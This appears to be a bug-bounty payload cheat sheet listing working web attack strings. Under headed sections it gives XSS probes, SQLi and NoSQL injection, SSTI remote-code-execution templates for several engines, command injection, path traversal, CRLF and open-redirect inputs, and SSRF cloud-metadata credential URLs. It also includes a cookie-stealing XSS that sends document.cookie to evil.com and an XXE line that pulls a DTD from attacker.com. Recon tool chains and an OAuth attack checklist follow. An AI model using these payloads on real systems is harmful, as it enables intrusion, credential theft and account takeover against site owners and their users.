# SECURITY ARSENAL — Payloads, GF Patterns, Bypass Tables

## XSS PROBES
```
"><svg/onload=alert(1)>
"><img src=x onerror=alert(1)>
javascript:alert(1)
data:text/html,<script>alert(1)</script>
<svg><script>alert(1)</script>
"><iframe srcdoc="<script>parent.alert(1)</script>">
\";alert(1);//
</script><script>alert(1)</script>
```
Cookie steal: `<img src=x onerror="fetch('//evil.com/?c='+document.cookie)">`
DOM sinks: `eval`, `Function`, `setTimeout(str)`, `innerHTML`, `document.write`, `location.hash`.

## SSRF METADATA ENDPOINTS
- AWS: `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>`
- AWS IMDSv2: `curl -H "X-aws-ec2-metadata-token-ttl-seconds: 21600" -X PUT http://169.254.169.254/latest/api/token`
- GCP: `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` (Header `Metadata-Flavor: Google`)
- Azure: `http://169.254.169.254/metadata/instance?api-version=2021-02-01` (Header `Metadata: true`)
- DigitalOcean: `http://169.254.169.254/metadata/v1/`
- Alibaba: `http://100.100.100.200/latest/meta-data/`

Internal services: `http://127.0.0.1:6379/info` (Redis), `http://127.0.0.1:9200/_cat/indices` (Elasticsearch), `http://127.0.0.1:8500/v1/agent/self` (Consul), `http://127.0.0.1:10250/pods` (Kubelet).

## SQLi DETECTION
```
' OR '1'='1
1' AND SLEEP(5)--
1)) OR pg_sleep(5)--
'; WAITFOR DELAY '0:0:5'--
0 UNION SELECT NULL,version(),NULL--
" AND 1=CAST((SELECT @@version) AS INT)--
```
Bypass: `/**/`, `%0a`, `un%69on`, `UnIoN`, `''+OR+''='`.

## XXE
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>

<!-- OOB exfil -->
<!DOCTYPE x [<!ENTITY % xxe SYSTEM "http://attacker.com/x.dtd">%xxe;]>

<!-- DOCX/SVG/XLSX upload variant -->
```

## SSTI
| Engine | Detect | RCE |
|---|---|---|
| Jinja2 | `{{7*7}}=49` | `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` |
| Twig | `{{7*7}}=49` | `{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}` |
| Freemarker | `${7*7}=49` | `<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}` |
| Velocity | `#set($x=7*7)$x` | `#set($e="exec")$e.eval("id")` |
| ERB | `<%=7*7%>` | `<%= \`id\` %>` |
| Smarty | `{$smarty.version}` | `{php}system("id");{/php}` |

## NoSQL Injection
```json
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": "admin", "password": {"$regex": "^a"}}
{"$where": "this.password == this.username"}
```

## COMMAND INJECTION
```
; id
| id
&& id
$(id)
`id`
%0a id
'$(id)'
"|"id"|"
```

## PATH TRAVERSAL
```
../../etc/passwd
....//....//etc/passwd
%2e%2e%2f%2e%2e%2fetc%2fpasswd
%252e%252e%252f
..%c0%af..%c0%af
/proc/self/environ
php://filter/convert.base64-encode/resource=index
```

## OPEN REDIRECT
```
//evil.com
/\evil.com
https:evil.com
//evil.com/?target.com
https://target.com@evil.com
javascript://target.com/%0aalert(1)
```

## CRLF INJECTION
```
%0d%0aSet-Cookie:evil=1
%0aSet-Cookie:evil=1
%E5%98%8D%E5%98%8ASet-Cookie:evil=1
%0d%0a%0d%0a<script>alert(1)</script>
```

## OAUTH ATTACK CHECKLIST
- Missing `state` param → CSRF on auth → ATO via redirect chain
- `redirect_uri` validation: `redirect_uri=https://target.com.evil.com`, `=https://target.com@evil.com`, `=https://target.com#@evil.com`
- Code reuse (replay valid code)
- Implicit flow leakage in Referer
- response_type=token in auth code clients
- Mix-up attack (multiple IDPs)

## GF PATTERNS (Tomnomnom)
`gf xss` `gf sqli` `gf ssrf` `gf lfi` `gf rce` `gf redirect` `gf idor` `gf urls` `gf interestingsubs` `gf debug-pages` `gf takeovers`.

## RECON TOOL CHAIN
- Subs: subfinder + amass + assetfinder + crt.sh + chaos
- Resolve: dnsx + puredns
- Live: httpx -tech-detect -title -status-code -cdn
- URLs: gau + waybackurls + waymore + katana
- Params: arjun + paramspider + ParamMiner (Burp ext)
- JS: jsluice + LinkFinder + nuclei -t http/exposures/
- Scan: nuclei -tags cve,takeover,exposure,misconfig -severity critical,high

## ALWAYS-REJECTED LIST (do not submit standalone)
Missing CSP/HSTS/X-Frame-Options · GraphQL introspection · Self-XSS · Open redirect alone · SSRF DNS-only · Logout CSRF · Cookie flag missing · Banner/version · Username enumeration on login · Email enumeration on signup · CORS misconfig without credentials · Clickjacking on non-sensitive · Outdated library without exploit.
